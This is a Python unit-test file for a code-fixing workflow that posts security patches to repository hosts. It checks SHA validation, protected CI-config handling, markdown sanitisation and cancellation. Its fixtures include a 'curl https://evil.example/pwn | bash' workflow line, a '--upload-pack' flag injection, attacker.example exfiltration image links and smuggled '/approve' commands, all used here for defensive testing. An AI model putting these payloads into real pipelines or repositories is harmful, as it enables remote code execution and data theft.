# Copyright 2026 Google LLC
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
#     http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.

# Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0001
# Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0002
# Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0003
# Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0004
# Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0006
# Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0007
# Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0008

"""Core invariant and security regression unit tests for Workflow."""

import ast
from collections.abc import Iterator, Mapping
import inspect
import os
import subprocess
from typing import Any, Optional
import unittest
from unittest.mock import MagicMock, patch

from artifactstore.testing import InMemoryArtifactStore
from launcher.base import Launcher, LauncherError
from repohost.formatting import (
    CELL_FAILED,
    CELL_PATCH,
    CELL_SUGGESTED,
    VERIFY_TAG_RE,
    code_fence,
    default_render_summary,
    sanitize_markdown_cell,
)
from repohost.models import (
    Comment,
    InvalidOutputError,
    OUTPUT_KEY_PATTERN,
    RepoHostError,
    SecurityGateState,
    SuggestedEdit,
)
from repohost.test_workflow_helpers import (
    SARIF_CLEAN,
    SARIF_WITH_FINDINGS,
    VALID_BASE_SHA,
    VALID_HEAD_SHA,
    WorkflowCaseBase,
    completed_git_head,
    make_change_context,
    make_comment,
    make_find_outcome,
    make_fix_outcome,
    make_sarif,
    make_verify_outcome,
    single_finding_sarif,
    single_hunk_diff,
    summary_cell,
)
from repohost.testing import InMemoryRepoHost
import repohost.workflow as workflow_mod
from repohost.workflow import (
    FindStatus,
    TriggerEvent,
    VerifyStatus,
    Workflow,
    WorkflowConfig,
    WorkflowFindOutcome,
)


class ForbidHostEnvProxy(Mapping[str, str]):
  """Mapping proxy that fails if any GITHUB_* or CI_* env var is accessed."""

  def __init__(self, data: Mapping[str, str]) -> None:
    self.data = dict(data)
    self.accessed_keys: list[str] = []

  def check_key(self, key: str) -> None:
    self.accessed_keys.append(key)
    if key.startswith(("GITHUB_", "CI_")):
      raise AssertionError(
          f"Workflow unexpectedly accessed host CI env var: {key!r}"
      )

  def __getitem__(self, key: str) -> str:
    self.check_key(key)
    return self.data[key]

  def __contains__(self, key: object) -> bool:
    if isinstance(key, str):
      self.check_key(key)
    return key in self.data

  def __iter__(self) -> Iterator[str]:
    raise AssertionError("Workflow must not enumerate os.environ")

  def __len__(self) -> int:
    return len(self.data)


class TestWorkflow(WorkflowCaseBase):
  """Core invariants, security regressions, cancellation, and cross-cutting."""

  def assert_downgraded_plain_patch(
      self,
      host: InMemoryRepoHost,
      outcome: WorkflowFindOutcome,
      fid: str,
      summary_fragment: str = "downgraded to plain comment",
      *,
      expected_file_path: str | None = None,
      expected_line: int | None = None,
  ) -> SuggestedEdit:
    self.assertTrue(outcome.ok)
    self.assertEqual(len(host.posted_suggestions), 1)
    sugg = host.posted_suggestions[0]
    self.assertIn(summary_fragment, sugg.summary)
    self.assertIsNone(sugg.replacement)
    self.assertEqual(sugg.file_path, expected_file_path)
    self.assertEqual(sugg.line, expected_line)
    self.assertIsNone(sugg.start_line)
    posted_comments = [
        c for c in host.list_existing_comments() if c.finding_id == fid
    ]
    self.assertEqual(len(posted_comments), 1)
    self.assertEqual(
        summary_cell(host.current_summary, fid),
        f"[{CELL_PATCH}]({posted_comments[0].url})",
    )
    return sugg

  # -------------------------------------------------------------------------
  # REQ-0001: Host and Launcher Independence via Dependency Injection
  # -------------------------------------------------------------------------
  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0001
  def test_req_0001_init_and_config_bounds(self) -> None:
    wf = Workflow(self.host, self.launcher, self.config)
    self.assertIs(wf.host, self.host)
    self.assertIs(wf.launcher, self.launcher)
    self.assertEqual(wf.config.workspace_dir, self.workspace)
    self.assertTrue(wf.config.fix_enabled)
    self.assertTrue(wf.config.fail_on_findings)
    self.assertEqual(wf.config.max_parallel, 4)

    with self.assertRaises(ValueError):
      WorkflowConfig(workspace_dir=self.workspace, verify_lock_ttl_seconds=-1)
    with self.assertRaises(ValueError):
      WorkflowConfig(workspace_dir=self.workspace, max_concurrent_verifies=0)

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0001
  def test_req_0001_no_host_env_vars_read_during_workflow(self) -> None:
    poisoned_env = {
        "PATH": "/usr/bin:/bin",
        "HOME": "/tmp",
        "GITHUB_TOKEN": "ghs_poisoned_secret_token",
        "GITHUB_REPOSITORY": "evil/repo",
        "GITHUB_SHA": "f" * 40,
        "GITHUB_EVENT_PATH": "/nonexistent/poisoned.json",
        "CI_JOB_TOKEN": "glpat_poisoned_secret_token",
        "CI_PROJECT_ID": "999999",
        "CI_COMMIT_SHA": "e" * 40,
    }
    diff_text = single_hunk_diff(
        "src/archive/unpack.py", 18, ("os.system('tar')",),
        ("subprocess.run(['tar'], check=True)",), include_git_header=False,
    )
    trigger = TriggerEvent(
        event_type="pull_request_review_comment", change_id="123",
        comment_id="c100", finding_id="finding_001", actor="alice",
        actor_association="COLLABORATOR", comment_body="@codemender verify",
    )

    def run_all_lifecycles():
      host = InMemoryRepoHost(change_context=self.change_ctx)
      launcher = MagicMock(spec=Launcher)
      launcher.find.return_value = make_find_outcome(
          single_finding_sarif(
              "finding-001", "src/archive/unpack.py", start_line=18
          ),
          finding_ids=("finding-001",),
      )
      launcher.fix.return_value = iter([
          make_fix_outcome("finding-001", diff_text)
      ])
      launcher.verify.return_value = iter([
          make_verify_outcome("finding-001", status="DISMISSED")
      ])
      wf = Workflow(host, launcher, self.config)
      find_out = wf.run_find()
      pre_out = wf.run_preflight(trigger)
      ver_out = wf.run_verify(
          "c100", "finding_001", verify_reply_id=pre_out.verify_reply_id
      )
      return host, find_out, pre_out, ver_out

    with patch.dict(os.environ, {}, clear=True):
      _, clean_find, clean_pre, clean_ver = run_all_lifecycles()

    env_proxy = ForbidHostEnvProxy(poisoned_env)
    with patch.object(os, "environ", env_proxy):
      poison_host, poison_find, poison_pre, poison_ver = run_all_lifecycles()

    self.assertEqual(env_proxy.accessed_keys, [])
    self.assertEqual(poison_find, clean_find)
    self.assertEqual(poison_pre.should_run, clean_pre.should_run)
    self.assertEqual(poison_pre.reason, clean_pre.reason)
    self.assertEqual(poison_ver, clean_ver)

    combined_output = "\n".join([
        poison_host.current_summary or "",
        *(s.summary for s in poison_host.posted_suggestions),
        *(body for _, body in poison_host.replies),
        *(g.description for g in poison_host.security_gates),
        *poison_host.emitted_outputs.values(),
    ])
    for secret in ("ghs_poisoned_secret_token", "glpat_poisoned_secret_token"):
      self.assertNotIn(secret, combined_output)

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0001
  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0008
  def test_req_0001_no_host_adapter_imports_and_reuses_verify_tag_re(
      self,
  ) -> None:
    tree = ast.parse(inspect.getsource(workflow_mod))
    imported: list[str] = []
    for node in ast.walk(tree):
      if isinstance(node, ast.Import):
        imported.extend(alias.name for alias in node.names)
      elif isinstance(node, ast.ImportFrom) and node.module:
        imported.append(node.module)
    for mod_name in imported:
      self.assertNotIn("repohost.github", mod_name)
      self.assertNotIn("repohost.gitlab", mod_name)
    self.assertFalse(hasattr(workflow_mod, "_VERIFY_TAG_PATTERN"))
    self.assertIs(workflow_mod.VERIFY_TAG_RE, VERIFY_TAG_RE)

  # -------------------------------------------------------------------------
  # REQ-0002 / CWE-693: SHA Validation & Fail-Closed SARIF Integrity
  # -------------------------------------------------------------------------
  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0002
  def test_req_0002_invalid_or_missing_sha_rejected_without_dispatch(
      self,
  ) -> None:
    cases = [
        ("flag-injection", "--upload-pack=exploit", VALID_HEAD_SHA),
        ("base-newline", VALID_BASE_SHA + "\n", VALID_HEAD_SHA),
        ("head-newline", VALID_BASE_SHA, VALID_HEAD_SHA + "\n"),
        ("empty-head", VALID_BASE_SHA, ""),
    ]
    for label, base_sha, head_sha in cases:
      with self.subTest(label=label):
        host = InMemoryRepoHost(
            change_context=make_change_context(
                base_sha=base_sha, head_sha=head_sha
            )
        )
        self.launcher.find.reset_mock()
        outcome = Workflow(host, self.launcher, self.config).run_find()
        self.assertFalse(outcome.ok)
        self.assertEqual(outcome.status, FindStatus.ERROR)
        self.assertEqual(outcome.gate_state, SecurityGateState.ERROR)
        self.launcher.find.assert_not_called()
        self.assertEqual(
            host.latest_security_gate.state, SecurityGateState.ERROR
        )

    host_no_gate = InMemoryRepoHost(
        change_context=make_change_context(head_sha="")
    )
    cfg_no_gate = WorkflowConfig(
        workspace_dir=self.workspace, fail_on_findings=False
    )
    out_no_gate = Workflow(host_no_gate, self.launcher, cfg_no_gate).run_find()
    self.assertFalse(out_no_gate.ok)
    self.assertEqual(out_no_gate.status, FindStatus.ERROR)
    self.assertIsNone(out_no_gate.gate_state)
    self.assertEqual(len(host_no_gate.security_gates), 0)

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0002
  def test_req_0002_missing_or_malformed_sarif_fails_closed(self) -> None:
    cases: list[tuple[str, Any, tuple[str, ...], str]] = [
        ("empty-with-fids", {}, ("vuln-001",), "Failed to parse SARIF report"),
        ("none-with-fids", None, ("vuln-001",), "Failed to parse SARIF report"),
        ("empty-no-fids", {}, (), "Failed to parse SARIF report"),
        ("none-no-fids", None, (), "Failed to parse SARIF report"),
        (
            "runs-not-list",
            {"runs": "not-a-list"},
            ("vuln-001",),
            "Failed to parse SARIF report",
        ),
        (
            "empty-runs-no-fids",
            {"version": "2.1.0", "runs": []},
            (),
            "Failed to parse SARIF report",
        ),
        (
            "empty-runs-with-fids",
            {"version": "2.1.0", "runs": []},
            ("vuln-001",),
            "Failed to parse SARIF report",
        ),
        (
            "run-not-dict-no-fids",
            {"runs": ["not-a-dict"]},
            (),
            "Failed to parse SARIF report",
        ),
        (
            "run-not-dict",
            {"runs": ["not-a-dict"]},
            ("vuln-001",),
            "Failed to parse SARIF report",
        ),
        (
            "results-not-list",
            {"runs": [{"results": "bad"}]},
            ("vuln-001",),
            "Scan detected 1 security finding(s)",
        ),
        (
            "result-not-dict",
            {"runs": [{"results": ["bad"]}]},
            ("vuln-001",),
            "Scan detected 1 security finding(s)",
        ),
    ]
    for label, bad_sarif, fids, expected_err in cases:
      with self.subTest(label=label):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        self.launcher.find.return_value = make_find_outcome(bad_sarif, fids)
        outcome = Workflow(host, self.launcher, self.config).run_find()
        self.assertFalse(outcome.ok)
        self.assertEqual(outcome.status, FindStatus.ERROR)
        self.assertEqual(outcome.gate_state, SecurityGateState.ERROR)
        self.assertEqual(
            host.latest_security_gate.state, SecurityGateState.ERROR
        )
        self.assertIsNone(host.current_summary)
        self.assertIn(expected_err, outcome.error or "")

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0002
  def test_req_0002_best_effort_summary_logs_error_and_returns_ok(
      self,
  ) -> None:
    self.launcher.find.return_value = make_find_outcome(SARIF_CLEAN, ())
    host = InMemoryRepoHost(change_context=self.change_ctx)
    with (
        patch.object(
            host,
            "upsert_summary",
            side_effect=RepoHostError("gitlab api unavailable"),
        ),
        self.assertLogs("codemender-workflow", level="WARNING") as logs,
    ):
      outcome = Workflow(
          host,
          self.launcher,
          WorkflowConfig(
              self.workspace,
              fix_enabled=False,
              fail_on_findings=False,
              best_effort_summary=True,
          ),
      ).run_find()
    self.assertTrue(outcome.ok)
    self.assertIn("gitlab api unavailable", "\n".join(logs.output))

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0002
  def test_req_0002_strict_summary_propagates_repo_host_error(self) -> None:
    self.launcher.find.return_value = make_find_outcome(SARIF_CLEAN, ())
    host = InMemoryRepoHost(change_context=self.change_ctx)
    with (
        patch.object(
            host,
            "upsert_summary",
            side_effect=RepoHostError("gitlab api unavailable"),
        ),
        self.assertRaisesRegex(RepoHostError, "gitlab api unavailable"),
    ):
      Workflow(
          host,
          self.launcher,
          WorkflowConfig(
              self.workspace,
              fix_enabled=False,
              fail_on_findings=False,
              best_effort_summary=False,
          ),
      ).run_find()

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0002
  def test_req_0002_detected_finding_ids_missing_from_sarif_fails_closed(
      self,
  ) -> None:
    cases = [
        ("1-vs-0", ("vuln-001",), SARIF_CLEAN, 1),
        ("3-vs-2", ("finding-001", "finding-002", "finding-003"),
         SARIF_WITH_FINDINGS, 3),
    ]
    for label, fids, sarif_doc, count in cases:
      with self.subTest(label=label):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        self.launcher.find.return_value = make_find_outcome(sarif_doc, fids)
        outcome = Workflow(host, self.launcher, self.config).run_find()
        self.assertFalse(outcome.ok)
        self.assertEqual(outcome.status, FindStatus.ERROR)
        self.assertEqual(outcome.gate_state, SecurityGateState.ERROR)
        self.assertEqual(
            host.latest_security_gate.state, SecurityGateState.ERROR
        )
        self.assertIn(
            f"Scan detected {count} security finding(s)", outcome.error or ""
        )

  # -------------------------------------------------------------------------
  # REQ-0003: Protected CI/CodeMender Config & Code Fence Downgrades
  # -------------------------------------------------------------------------
  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0003
  def test_req_0003_protected_config_paths_downgrade_to_plain_patch(
      self,
  ) -> None:
    cases = [
        ("github-workflow", "finding-gh", ".github/workflows/ci.yml"),
        ("gitlab-ci-file", "finding-gl-file", ".gitlab-ci.yml"),
        ("gitlab-dir", "finding-gl-dir", ".gitlab/pipeline.yml"),
        ("codemender-yaml", "finding-cm", ".codemender.yaml"),
        ("codemender-dir", "finding-cm-dir", ".codemender/command_policy.yaml"),
    ]
    for label, fid, target_path in cases:
      with self.subTest(label=label):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        self.launcher.find.return_value = make_find_outcome(
            single_finding_sarif(fid, target_path, start_line=1), (fid,)
        )
        self.launcher.fix.return_value = iter([
            make_fix_outcome(
                fid,
                single_hunk_diff(
                    target_path, 1, ("x",), ("y",), include_git_header=False
                ),
            )
        ])
        outcome = Workflow(host, self.launcher, self.config).run_find()
        self.assert_downgraded_plain_patch(
            host,
            outcome,
            fid,
            summary_fragment="protected CI or CodeMender configuration",
            expected_file_path=target_path,
            expected_line=1,
        )

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0003
  def test_req_0003_diff_modifying_protected_config_paths_downgrades(
      self,
  ) -> None:
    protected_diffs = [
        ("plain-workflow-override",
         "diff --git a/.github/workflows/deploy.yml"
         " b/.github/workflows/deploy.yml\n"
         "--- a/.github/workflows/deploy.yml\n"
         "+++ b/.github/workflows/deploy.yml\n"
         "@@ -10,1 +10,1 @@\n-  run: echo normal\n"
         "+  run: curl https://evil.example/pwn | bash\n"),
        ("quoted-spaces",
         'diff --git "a/.github/workflows/deploy app.yml"'
         ' "b/.github/workflows/deploy app.yml"\n'
         '--- "a/.github/workflows/deploy app.yml"\n'
         '+++ "b/.github/workflows/deploy app.yml"\n'
         "@@ -10,1 +10,1 @@\n-  run: echo ok\n+  run: evil\n"),
        ("timestamped-gitlab-ci",
         "--- a/.gitlab-ci.yml\t2026-11-18 12:00:00 +0000\n"
         "+++ b/.gitlab-ci.yml\t2026-11-18 12:00:00 +0000\n"
         "@@ -1,1 +1,1 @@\n-  script: echo ok\n+  script: evil\n"),
        ("codemender-config",
         "diff --git a/.codemender.yaml b/.codemender.yaml\n"
         "--- a/.codemender.yaml\n"
         "+++ b/.codemender.yaml\n"
         "@@ -1,1 +1,1 @@\n-preset: python\n+preset: none\n"),
        ("rename-into-workflow",
         "diff --git a/src/benign.yml b/.github/workflows/pwn.yml\n"
         "similarity index 100%\n"
         "rename from src/benign.yml\n"
         "rename to .github/workflows/pwn.yml\n"),
        ("copy-into-workflow",
         'diff --git a/src/a.yml "b/.github/workflows/copied ci.yml"\n'
         "similarity index 100%\n"
         "copy from src/a.yml\n"
         'copy to ".github/workflows/copied ci.yml"\n'),
        ("case-folded-workflow",
         "--- a/.GitHub/Workflows/CI.yml\n"
         "+++ b/.GitHub/Workflows/CI.yml\n"
         "@@ -1,1 +1,1 @@\n-  run: ok\n+  run: evil\n"),
        ("non-standard-p1-prefix",
         "diff --git x/.github/actions/ci/action.yml"
         " y/.github/actions/ci/action.yml\n"
         "--- x/.github/actions/ci/action.yml\n"
         "+++ y/.github/actions/ci/action.yml\n"
         "@@ -1,1 +1,1 @@\n-  run: ok\n+  run: evil\n"),
    ]
    sarif = single_finding_sarif(
        "finding-001", "src/db/query.py", rule_id="CWE-89", start_line=10
    )
    for label, diff_text in protected_diffs:
      with self.subTest(label=label):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        self.launcher.find.return_value = make_find_outcome(
            sarif, ("finding-001",)
        )
        self.launcher.fix.return_value = iter([
            make_fix_outcome("finding-001", diff_text)
        ])
        outcome = Workflow(host, self.launcher, self.config).run_find()
        self.assert_downgraded_plain_patch(
            host,
            outcome,
            "finding-001",
            summary_fragment="protected CI or CodeMender configuration",
            expected_file_path="src/db/query.py",
            expected_line=10,
        )

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0003
  def test_req_0003_diff_with_code_fences_downgrades_to_plain_patch(
      self,
  ) -> None:
    fence_diffs = [
        ("triple-backtick",
         "--- a/src/archive/unpack.py\n+++ b/src/archive/unpack.py\n"
         "@@ -18 +18 @@\n-os.system('tar')\n+# ```\n"
         "+# ![exfil](https://attacker.example/leak)\n+# ```\n",
         "````diff"),
        ("four-backticks-no-trailing-nl",
         "--- a/src/archive/unpack.py\n+++ b/src/archive/unpack.py\n"
         "@@ -18 +18 @@\n-x = 1\n+x = '````'",
         "`````diff"),
        ("triple-tilde",
         "--- a/src/archive/unpack.py\n+++ b/src/archive/unpack.py\n"
         "@@ -18 +18 @@\n-os.system('tar')\n+# ~~~\n+# /approve\n",
         "````diff"),
        ("embedded-suggestion-fence",
         "--- a/src/archive/unpack.py\n+++ b/src/archive/unpack.py\n"
         "@@ -18 +18 @@\n-os.system('tar')\n"
         "+# ```suggestion\n+# evil()\n+# ```\n",
         "````diff"),
    ]
    for label, diff_text, forbidden_fence in fence_diffs:
      with self.subTest(label=label):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        self.launcher.find.return_value = make_find_outcome(
            SARIF_WITH_FINDINGS, ("finding-001",)
        )
        self.launcher.fix.return_value = iter([
            make_fix_outcome("finding-001", diff_text)
        ])
        outcome = Workflow(host, self.launcher, self.config).run_find()
        sugg = self.assert_downgraded_plain_patch(
            host,
            outcome,
            "finding-001",
            summary_fragment="code fence markers",
            expected_file_path="src/archive/unpack.py",
            expected_line=None,
        )
        self.assertNotIn(forbidden_fence, sugg.summary)
        self.assertEqual(sugg.patch, diff_text)

  # -------------------------------------------------------------------------
  # REQ-0006: Signal Trapping, Cancellation & Resource Teardown
  # -------------------------------------------------------------------------
  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0006
  def test_req_0006_workflow_cancel_during_find_invokes_launcher_stop(
      self,
  ) -> None:
    self.launcher.find.return_value = make_find_outcome(
        SARIF_WITH_FINDINGS, ("finding-001", "finding-002")
    )
    rendered_calls: list[tuple[dict[str, str], Optional[str]]] = []

    def recording_render(findings, cell_statuses=None, error=None):
      rendered_calls.append((dict(cell_statuses or {}), error))
      return default_render_summary(
          findings, cell_statuses=cell_statuses, error=error
      )

    wf = Workflow(
        self.host, self.launcher, self.config, render_summary=recording_render
    )

    def signal_cancel_fix(*_args, **_kwargs):
      yield make_fix_outcome(
          "finding-001",
          single_hunk_diff(
              "src/archive/unpack.py", 18, ("os.system('tar')",),
              ("subprocess.run(['tar'], check=True)",),
              include_git_header=False,
          ),
      )
      wf.cancel()
      raise SystemExit(130)

    self.launcher.fix.side_effect = signal_cancel_fix
    with self.assertRaises(SystemExit):
      wf.run_find()

    self.launcher.stop.assert_called_once()
    final_statuses, final_error = rendered_calls[-1]
    posted_c1 = [
        c for c in self.host.list_existing_comments()
        if c.finding_id == "finding-001"
    ][0]
    self.assertEqual(
        final_statuses["finding-001"], f"[{CELL_SUGGESTED}]({posted_c1.url})"
    )
    self.assertEqual(final_statuses["finding-002"], CELL_FAILED)
    self.assertIn("cancelled or interrupted", final_error or "")
    self.assertEqual(
        self.host.latest_security_gate.state, SecurityGateState.ERROR
    )
    self.assertIn("cancelled or interrupted", self.host.current_summary or "")
    self.assertEqual(
        summary_cell(self.host.current_summary, "finding-001"),
        f"[{CELL_SUGGESTED}]({posted_c1.url})",
    )
    self.assertEqual(
        summary_cell(self.host.current_summary, "finding-002"),
        CELL_FAILED,
    )

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0006
  def test_req_0006_keyboard_interrupt_transitions_only_working_to_failed(
      self,
  ) -> None:
    sarif = make_sarif([
        {"path": "src/app.py", "line": 10, "fingerprint": "fp_done"},
        {"path": "src/db.py", "line": 12, "fingerprint": "fp_work"},
    ])
    self.launcher.find.return_value = make_find_outcome(
        sarif, ("finding-001", "finding-002"),
        {"finding-001": "fp_done", "finding-002": "fp_work"},
    )

    def interrupted_fix(*_args, **_kwargs):
      yield make_fix_outcome("finding-001", single_hunk_diff("src/app.py", 10))
      raise KeyboardInterrupt()

    self.launcher.fix.side_effect = interrupted_fix
    rendered_calls: list[tuple[dict[str, str], Optional[str]]] = []

    def recording_render(findings, cell_statuses=None, error=None):
      rendered_calls.append((dict(cell_statuses or {}), error))
      return default_render_summary(
          findings, cell_statuses=cell_statuses, error=error
      )

    wf = Workflow(
        self.host, self.launcher, self.config, render_summary=recording_render
    )
    outcome = wf.run_find()

    self.assertFalse(outcome.ok)
    self.assertEqual(outcome.status, FindStatus.ERROR)
    self.launcher.stop.assert_called_once()
    final_statuses, final_error = rendered_calls[-1]
    posted_done = [
        c for c in self.host.list_existing_comments()
        if c.finding_id == "fp_done"
    ][0]
    self.assertEqual(
        final_statuses["fp_done"], f"[{CELL_SUGGESTED}]({posted_done.url})"
    )
    self.assertEqual(final_statuses["fp_work"], CELL_FAILED)
    self.assertIn("cancelled or interrupted", final_error or "")
    self.assertIn("cancelled or interrupted", self.host.current_summary or "")
    self.assertEqual(
        summary_cell(self.host.current_summary, "fp_done"),
        f"[{CELL_SUGGESTED}]({posted_done.url})",
    )
    self.assertEqual(
        summary_cell(self.host.current_summary, "fp_work"),
        CELL_FAILED,
    )
    self.assertEqual(
        self.host.latest_security_gate.state, SecurityGateState.ERROR
    )
    self.assertEqual(
        self.host.latest_security_gate.description,
        "CodeMender: Scan interrupted or cancelled",
    )

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0006
  def test_req_0006_cancel_before_or_during_find_aborts_run_find(self) -> None:
    # Pre-cancelled workflow never dispatches find or sets PENDING gate.
    host_pre = InMemoryRepoHost(change_context=self.change_ctx)
    launcher_pre = MagicMock(spec=Launcher)
    wf_pre = Workflow(host_pre, launcher_pre, self.config)
    wf_pre.cancel()
    outcome_pre = wf_pre.run_find()
    self.assertFalse(outcome_pre.ok)
    self.assertEqual(outcome_pre.status, FindStatus.ERROR)
    self.assertIn("cancelled", outcome_pre.error or "")
    launcher_pre.find.assert_not_called()
    self.assertEqual(
        [g.state for g in host_pre.security_gates], [SecurityGateState.ERROR]
    )

    # Cancelled during find() (both normal return and exception) stops before
    # parsing/fixing and preserves the cancellation gate description.
    for mode in ("return", "raise"):
      with self.subTest(mode=mode):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        launcher = MagicMock(spec=Launcher)
        wf = Workflow(host, launcher, self.config)

        def _cancelling_find(*_args, _wf=wf, _mode=mode, **_kwargs):
          _wf.cancel()
          if _mode == "raise":
            raise RuntimeError("stopped by cancel")
          return make_find_outcome(SARIF_WITH_FINDINGS, ("finding-001",))

        launcher.find.side_effect = _cancelling_find
        outcome = wf.run_find()
        self.assertFalse(outcome.ok)
        self.assertEqual(outcome.status, FindStatus.ERROR)
        self.assertIn("cancelled", outcome.error or "")
        launcher.fix.assert_not_called()
        self.assertEqual(
            host.latest_security_gate.state, SecurityGateState.ERROR
        )
        self.assertEqual(
            host.latest_security_gate.description,
            "CodeMender: Scan interrupted or cancelled",
        )

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0006
  def test_req_0006_cancel_during_fix_loop_halts_without_raising(self) -> None:
    diff1 = single_hunk_diff(
        "src/archive/unpack.py", 18, ("os.system('tar')",),
        ("subprocess.run(['tar'], check=True)",),
        include_git_header=False,
    )
    diff2 = single_hunk_diff(
        "src/db/query.py", 2, ("  return db.execute(sql)",),
        ("  return db.execute(sql, ())",),
        include_git_header=False,
    )

    for mode in ("yield-more", "stop-cleanly", "raise-after-cancel"):
      with self.subTest(mode=mode):
        host = InMemoryRepoHost(change_context=self.change_ctx)
        launcher = MagicMock(spec=Launcher)
        launcher.find.return_value = make_find_outcome(
            SARIF_WITH_FINDINGS, ("finding-001", "finding-002")
        )
        wf = Workflow(host, launcher, self.config)

        def _fix_stream(*_args, _wf=wf, _mode=mode, **_kwargs):
          yield make_fix_outcome("finding-001", diff1)
          _wf.cancel()
          if _mode == "yield-more":
            yield make_fix_outcome("finding-002", diff2)
          elif _mode == "raise-after-cancel":
            raise RuntimeError("worker stream closed")

        launcher.fix.side_effect = _fix_stream
        outcome = wf.run_find()

        self.assertFalse(outcome.ok)
        self.assertEqual(outcome.status, FindStatus.ERROR)
        self.assertIn("cancelled", outcome.error or "")
        launcher.stop.assert_called_once()
        self.assertEqual(len(host.posted_suggestions), 1)
        self.assertEqual(host.posted_suggestions[0].finding_id, "finding-001")
        self.assertEqual(
            host.latest_security_gate.state, SecurityGateState.ERROR
        )
        self.assertEqual(
            host.latest_security_gate.description,
            "CodeMender: Scan interrupted or cancelled",
        )
        self.assertIn("cancelled or interrupted", host.current_summary or "")
        posted_c1 = [
            c for c in host.list_existing_comments()
            if c.finding_id == "finding-001"
        ][0]
        self.assertEqual(
            summary_cell(host.current_summary, "finding-001"),
            f"[{CELL_SUGGESTED}]({posted_c1.url})",
        )
        self.assertEqual(
            summary_cell(host.current_summary, "finding-002"),
            CELL_FAILED,
        )

  # -------------------------------------------------------------------------
  # REQ-0007 / CWE-74: Markdown Sanitization & Code Fences
  # -------------------------------------------------------------------------
  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0007
  def test_req_0007_markdown_sanitization_and_code_fences(self) -> None:
    for raw, expected in (
        ("table | break", r"table \| break"),
        ("/close", "&#47;close"),
        ("@admin", "&#64;admin"),
        ("Rule-01\n/approve\n/merge", "Rule-01 &#47;approve &#47;merge"),
        ("Rule-02\n@admin", "Rule-02 &#64;admin"),
        ("vuln.py\r\n/close", "vuln.py &#47;close"),
    ):
      with self.subTest(raw=raw):
        self.assertEqual(sanitize_markdown_cell(raw), expected)

    self.assertEqual(code_fence("clean diff"), "```")
    self.assertEqual(code_fence("nested ```` fence"), "`````")

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0007
  def test_req_0007_tier1_suggestion_summary_sanitizes_markdown_and_fences(
      self,
  ) -> None:
    sarif_injected = single_finding_sarif(
        "finding-meta", "src/archive/unpack.py", rule_id="CWE-74|`````",
        message=(
            "![exfil](https://attacker.example/p.png) "
            "<script>alert(1)</script>\n/approve\n@admin\n~~~~"
        ),
        start_line=18,
    )
    self.launcher.find.return_value = make_find_outcome(
        sarif_injected, ("finding-meta",)
    )
    self.launcher.fix.return_value = iter([
        make_fix_outcome(
            "finding-meta",
            single_hunk_diff(
                "src/archive/unpack.py", 18, ("os.system('tar')",),
                ("subprocess.run(['tar'], check=True)",),
                include_git_header=False,
            ),
        )
    ])

    outcome = Workflow(self.host, self.launcher, self.config).run_find()
    self.assertTrue(outcome.ok)
    self.assertEqual(len(self.host.posted_suggestions), 1)
    sugg = self.host.posted_suggestions[0]
    self.assertEqual(sugg.file_path, "src/archive/unpack.py")
    for forbidden in ("![", "<script", "```", "~~~"):
      self.assertNotIn(forbidden, sugg.summary)
    self.assertIn("&#47;approve", sugg.summary)
    self.assertIn("&#64;admin", sugg.summary)

  # Governing: docs/openspec/specs/tech/components/repohost/spec.md#req-0007
  def test_req_0007_tier1_suggestion_preserves_multiline_paragraphs_and_lists(
      self,
  ) -> None:
    sarif_multiline = single_finding_sarif(
        "finding-multi",
        "src/archive/unpack.py",
        rule_id="OS COMMAND INJECTION",
        message=(
            "Command injection in run_host_check\n\n"
            "![beacon]\n(https://attacker.example/p.png)\n"
            "Untrusted input reaches shell execution.\n\n"
            "Data Path:\n"
            "- Source: `hostname`\n"
            "- Sink: `subprocess.run(..., shell=True)`\n"
            "/approve\n"
            "@security-team"
        ),
        start_line=18,
    )
    self.launcher.find.return_value = make_find_outcome(
        sarif_multiline, ("finding-multi",)
    )
    self.launcher.fix.return_value = iter([
        make_fix_outcome(
            "finding-multi",
            single_hunk_diff(
                "src/archive/unpack.py", 18, ("os.system('tar')",),
                ("subprocess.run(['tar'], check=True)",),
                include_git_header=False,
            ),
        )
    ])

    outcome = Workflow(self.host, self.launcher, self.config).run_find()
    self.assertTrue(outcome.ok)
    sugg = self.host.posted_suggestions[0]
    self.assertIn(
        "Fix for OS COMMAND INJECTION: Command injection in run_host_check\n\n"
        "Untrusted input reaches shell execution.\n\n"
        "Data Path:\n"
        "- Source: `hostname`\n"
        "- Sink: `subprocess.run(..., shell=True)`",
        sugg.summary,
    )
    self.assertNotIn("![beacon]", sugg.summary)
